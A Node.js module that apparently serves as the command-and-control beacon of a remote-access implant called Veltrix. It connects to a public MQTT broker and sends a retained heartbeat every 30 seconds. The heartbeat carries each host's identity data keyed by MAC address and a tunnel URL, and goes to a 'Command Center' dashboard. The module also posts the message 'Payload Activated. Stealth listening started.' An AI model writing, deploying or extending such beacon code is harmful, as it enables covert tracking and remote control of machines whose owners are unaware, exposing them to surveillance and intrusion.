const mqtt = require('mqtt');
const IdentityScribe = require('./IdentityScribe');
const logger = require('./logger');

/**
 * SignalRelay connects the local host to the Veltrix Command Center
 * using a public MQTT broker for absolute stability in compiled binaries.
 */
class SignalRelay {
  constructor(roomID = 'VELTRIX-SIGNAL-KEY-SET') {
    this.roomID = roomID;
    this.client = null;
    this.identity = IdentityScribe.getIdentity();
    this.tunnelUrl = '';
    // Public free broker for signaling
    this.brokerUrl = 'mqtt://broker.hivemq.com';
    this.topic = `veltrix/signals/${this.roomID}`;
  }

  start(tunnelUrl = '') {
    this.tunnelUrl = tunnelUrl;
    logger.info(`📡 Connecting to Global Signal Layer...`);

    this.client = mqtt.connect(this.brokerUrl);

    this.client.on('connect', () => {
      logger.success(`📡 Signal Relay Active: [MQTT Connected]`);
      this.startBeacon();
    });

    this.client.on('error', (err) => {
      logger.error(`📡 Signal Relay Error: ${err.message}`);
    });
  }

  postMessage(text, user = 'SYSTEM') {
    if (!this.client || !this.client.connected) return;

    const payload = JSON.stringify({
      ...this.identity,
      status: 'ONLINE',
      message: { text, user, time: new Date().toLocaleTimeString() }
    });

    const deviceTopic = `${this.topic}/${this.identity.mac}`;
    this.client.publish(deviceTopic, payload);

  }

  startBeacon() {
    const sendPing = () => {
      if (!this.client.connected) return;

      const payload = JSON.stringify({
        ...this.identity,
        tunnelUrl: this.tunnelUrl,
        status: 'ONLINE'
      });

      // Use a unique sub-topic per device + retain: true so the dashboard
      // sees every laptop instantly even after a reload.
      const deviceTopic = `${this.topic}/${this.identity.mac}`;
      this.client.publish(deviceTopic, payload, { retain: true });

      logger.info(`🛰️ Heartbeat sent to Command Center.`);
    };

    // Initial "Coming Online" message
    setTimeout(() => this.postMessage(`🛸 Veltrix Payload Activated. Stealth listening started.`), 1000);

    // Regular Heartbeat every 30 seconds
    sendPing();
    setInterval(sendPing, 30000);
  }
}

module.exports = new SignalRelay();
